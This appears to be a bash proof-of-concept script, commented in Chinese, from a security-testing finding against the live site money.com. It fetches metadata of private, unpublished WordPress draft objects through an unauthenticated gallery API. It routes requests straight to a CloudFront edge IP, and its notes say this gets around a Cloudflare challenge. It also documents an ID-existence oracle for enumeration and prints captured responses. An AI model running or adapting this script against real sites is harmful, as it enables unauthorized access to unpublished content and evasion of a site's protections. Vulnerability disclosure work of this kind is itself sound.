#!/usr/bin/env bash
# money.com apex /api/gallery/{id}/ —— 匿名读取 WordPress 私有 mwp_buffer（未发布稿缓冲）对象元数据
# 实测：task#12 / finding 520，2026-11-12，直连 CloudFront 边缘，无 Cookie
# 用法: bash poc.sh [ID]     默认 ID=6044130
set -u

HOST="money.com"
EDGE="${EDGE:-13.33.67.115}"   # CloudFront 边缘；失效时重新解析 money.com 的 CloudFront IP
ID="${1:-6044130}"
UA="${ARTEX_UA:-curl/8.18.0}"

C=(curl -sS --noproxy '*' --resolve "${HOST}:443:${EDGE}" \
      -H "User-Agent: ${UA}" -H 'Accept: */*' --max-time 20)

echo "== A) 核心：gallery 读私有对象 =="
"${C[@]}" -o /tmp/g.body -w '  HTTP %{http_code}  %{size_download}B  %{content_type}\n' \
  "https://${HOST}/api/gallery/${ID}/"
head -c 600 /tmp/g.body; echo

echo
echo "== B) 对照：同 ID 的 canonical post 处理器（期望 false） =="
"${C[@]}" -o /tmp/p.body -w '  HTTP %{http_code}  %{size_download}B\n' \
  "https://${HOST}/api/post/${ID}/"
head -c 200 /tmp/p.body; echo

echo
echo "== C) 对照：不存在的 ID（期望 []，存在性 oracle） =="
"${C[@]}" -o /tmp/n.body -w '  HTTP %{http_code}  %{size_download}B\n' \
  "https://${HOST}/api/gallery/999999999/"
head -c 100 /tmp/n.body; echo

echo
echo "== D) 对照：query 传 id 被忽略（必须用路径段） =="
"${C[@]}" -o /tmp/q.body -w '  HTTP %{http_code}  %{size_download}B\n' \
  "https://${HOST}/api/gallery/?id=${ID}"
head -c 100 /tmp/q.body; echo

# ================= 判据 =================
# 成立（三条同时）：
#  1) A 为 HTTP 200 + application/json，且 body 含 id/slug/title/url，slug 形如 mwp_buffer_post_<n>
#     （url 带 ?post_type=mwp_buffer&p=<ID>）→ 读到的是私有未发布稿缓冲对象；
#  2) B 对同一 ID 返回 5B 字面量 false（canonical 处理器拒绝）→ gallery 是独立缺口，非全站公开；
#  3) C 对不存在的 ID 返回 2B 字面量 [] → 存在/不存在可二分，可数字遍历枚举。
#
# 实测响应样本：
#  A: {"id":6044130,"slug":"mwp_buffer_post_6044129","title":"mwp_buffer_post_6044129",
#      "url":"http://money.com/?post_type=mwp_buffer&p=6044130","type":"normal",
#      "galleries":[6 条公开文章],"photos":[]}
#  B: false
#  C: []
#  D: {"error":[]}
#
# 历史佐证（2026-11-10，traffic 1794336478-4543）：
#  GET /api/post/6044130/ 曾返回 {"title":"Private: mwp_buffer_post_6044129","post_type":"mwp_buffer","available":true,...}
#  → 该 ID 确属 WordPress 私有未发布缓冲，不是公开文章。
#
# 常见失败原因：
#  - 403 + Cloudflare challenge 页：走的是默认边缘，加 --resolve 直连 CloudFront IP；
#  - 200 但 body 为 []：ID 不存在；
#  - 200 但返回公开文章列表：打错端点（列表而非 /api/gallery/{id}/）；
#  - query 带 id 无效：本端点只认路径段 ID。
#
# 影响：仅元数据（id/slug/title/url/post_type），无正文/口令/Token/邮箱。low。
# 只读验证，勿写入、勿批量囤正文。
